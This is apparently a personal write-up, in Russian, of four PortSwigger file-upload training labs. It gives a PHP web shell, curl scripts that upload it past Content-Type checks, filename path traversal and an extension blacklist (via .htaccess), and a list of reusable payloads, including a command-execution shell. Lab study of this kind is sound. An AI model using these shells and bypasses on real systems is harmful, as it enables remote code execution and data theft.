# File Upload — все техники (4/7 лабов)

**Platform:** PortSwigger WSA | **Category:** Web / File Upload | **Difficulty:** Apprentice–Practitioner | **Date:** 2026-05-17 | **Status:** ✅

---

## Суть

Во всех лабах цель одна: загрузить PHP web shell → выполнить его → прочитать `/home/carlos/secret` → сабмитить. Отличаются только защиты на загрузку.

**Shell:** `<?php echo file_get_contents("/home/carlos/secret"); ?>`

---

## Лабы и техники

| Лаб | Защита | Обход |
|-----|--------|-------|
| Simple RCE | Нет | Загружаем .php напрямую |
| Content-Type bypass | Проверяет Content-Type | Ставим `image/jpeg` при загрузке .php |
| Path traversal | Запускает только из avatars/ | `filename=..%2fshell.php` → файл в /files/ |
| Extension blacklist | Блокирует .php | Загружаем `.htaccess` + shell с кастомным расширением |

---

## Эксплуатация

### 1. Simple RCE
```bash
printf '<?php echo file_get_contents("/home/carlos/secret"); ?>' > shell.php

# Login
CSRF=$(curl -s -c c.txt LAB/login | grep -oP '(?<=name="csrf" value=")[^"]+')
curl -c c.txt -b c.txt -X POST LAB/login -d "username=wiener&password=peter&csrf=$CSRF" -Lo /dev/null

# Upload
MCSRF=$(curl -s -b c.txt LAB/my-account | grep -oP '(?<=name="csrf" value=")[^"]+' | head -1)
curl -b c.txt -c c.txt -X POST LAB/my-account/avatar \
  -F "avatar=@shell.php;type=image/png" -F "user=wiener" -F "csrf=$MCSRF"

# Читаем секрет
curl -b c.txt LAB/files/avatars/shell.php
```

### 2. Content-Type bypass
```bash
# Всё то же, но тип файла image/jpeg при загрузке .php
curl -b c.txt -X POST LAB/my-account/avatar \
  -F "avatar=@shell.php;filename=shell.php;type=image/jpeg" \
  -F "user=wiener" -F "csrf=$MCSRF"
```

### 3. Path traversal через имя файла
```bash
# filename с URL-encoded слэшем
curl -b c.txt -X POST LAB/my-account/avatar \
  -F $'avatar=@shell.php;filename=..%2fshell.php;type=image/png' \
  -F "user=wiener" -F "csrf=$MCSRF"

# Shell доступен уровнем выше avatars/
curl -b c.txt LAB/files/shell.php
```

### 4. Extension blacklist bypass через .htaccess
```bash
# Шаг 1: загружаем .htaccess с новым MIME-типом
printf 'AddType application/x-httpd-php .l33t' > .htaccess
curl -b c.txt -X POST LAB/my-account/avatar \
  -F $'avatar=@.htaccess;filename=.htaccess;type=text/plain' \
  -F "user=wiener" -F "csrf=$MCSRF"

# Шаг 2: загружаем shell с новым расширением
curl -b c.txt -X POST LAB/my-account/avatar \
  -F "avatar=@shell.php;filename=shell.l33t;type=image/png" \
  -F "user=wiener" -F "csrf=$MCSRF"

# Shell выполняется как PHP
curl -b c.txt LAB/files/avatars/shell.l33t
```

---

## Вывод

- Всегда пробовать: Content-Type bypass → path traversal → alternative extensions → .htaccess
- CSRF токен нужно получать заново перед каждым POST на /my-account/avatar
- Секрет сабмитить через `POST /submitSolution` с параметром `answer=`

---

## Пейлоады на будущее

```bash
# Web shell
<?php echo file_get_contents("/home/carlos/secret"); ?>
<?php system($_GET["cmd"]); ?>

# Content-Type bypass
-F "avatar=@shell.php;type=image/jpeg"

# Path traversal через filename
-F $'avatar=@shell.php;filename=..%2fshell.php'

# .htaccess новое расширение
AddType application/x-httpd-php .l33t
AddType application/x-httpd-php .php5

# Alternative extensions
.php5 .phtml .pHp .Php .phar
```

---

## References
- https://portswigger.net/web-security/file-upload
